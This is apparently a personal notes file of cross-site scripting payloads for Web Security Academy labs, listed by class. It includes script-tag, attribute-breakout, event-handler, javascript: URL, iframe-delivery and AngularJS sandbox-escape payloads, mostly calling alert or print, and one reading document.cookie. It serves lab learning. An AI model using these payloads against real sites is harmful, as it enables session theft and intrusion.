# Xss

### Class 1
```html

#In the search
<script>alert("XSS");</script>
```
### Class 2
```html
#In the comment
<script>alert("XSS");</script>
```
### Class 3
```html
#In the search
"><script>alert(0)</script>

```
### Class 4
```html
#In the search
<img src=o onerror=alert(0)>

```
### Class 5
```js
#In the url
javascript:alert(document.cookie)

```
### Class 6
```html
<iframe src="https://0a7200c80328988c81608f0400a7003d.web-security-academy.net/#" onload="this.src +='<img src=0 onerror=print()>'"></iframe>
```


### Class 7
```js
#In the search
" onmouseover="alert(0)

```

### Class 8
```js
#In the url form
javascript: alert(0)

```

### Class 9
```js
#In the search
esting'; alert(0);var testing='probando

tes';alert(0)//
```

### Class 10
```html
#In the url
</option></select><script>alert(0)</script>

```

### Class 11
```js
#Githud
https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master

{{constructor.constructor('alert(1)')()}}

hol\"*alert(0)}//

```

### Class 12
```js

### Reflected DOM XSS

hola\"*alert(0)}//
```


### Class 13
```html

### Reflected DOM XSS

<>img src=0 onerror =alert(0) >
```


### Class 14
```html
<iframe src="https://0ae9005b03de16cc8190982d00690038.web-security-academy.net/?search=<body onresize=print()>" ></iframe>
```

![classxss14](../img/classxss14.png)
![class14.1](../img/class14.1.png)


### Class 15
```html
<script>
location='https://0aa10053045f23a380ea12690070007e.web-security-academy.net/?search=<etiqueta id=x onfocus=alert(document.cookie) tabindex=1>#x';
</script>
```

### Class 16
```html
<svg><animateTransform+onbegin%3Dalert%280%29>
```

### Class 17
```js
https://0a7800430437dfdd81f09d2e00f90016.web-security-academy.net/?%27accesskey=%27x%27onclick=%27alert(0)


?%27accesskey=%27x%27onclick=%27alert(0)

```

### Class 18
```html
</script><script>alert(0)</script>
```

### Class 19
```js
testing\'+alert(0);//
```

### Class 20
```js
https://hola.com&apos;+alert(0)+&apos;
```

### Class 21
```js
${alert(0)}
```


### Class 22
```text
#Angular 

[1&amp;toString().constructor.prototype.charAt%3d[].join;[1]|orderBy:toString().constructor.fromCharCode(120,61,97,108,101,114,116,40,49,41)=1](https://tuurl/?search=1&amp;toString\(\).constructor.prototype.charAt%3d[].join;[1]|orderBy:toString\(\).constructor.fromCharCode\(120,61,97,108,101,114,116,40,49,41\)=1)

0
```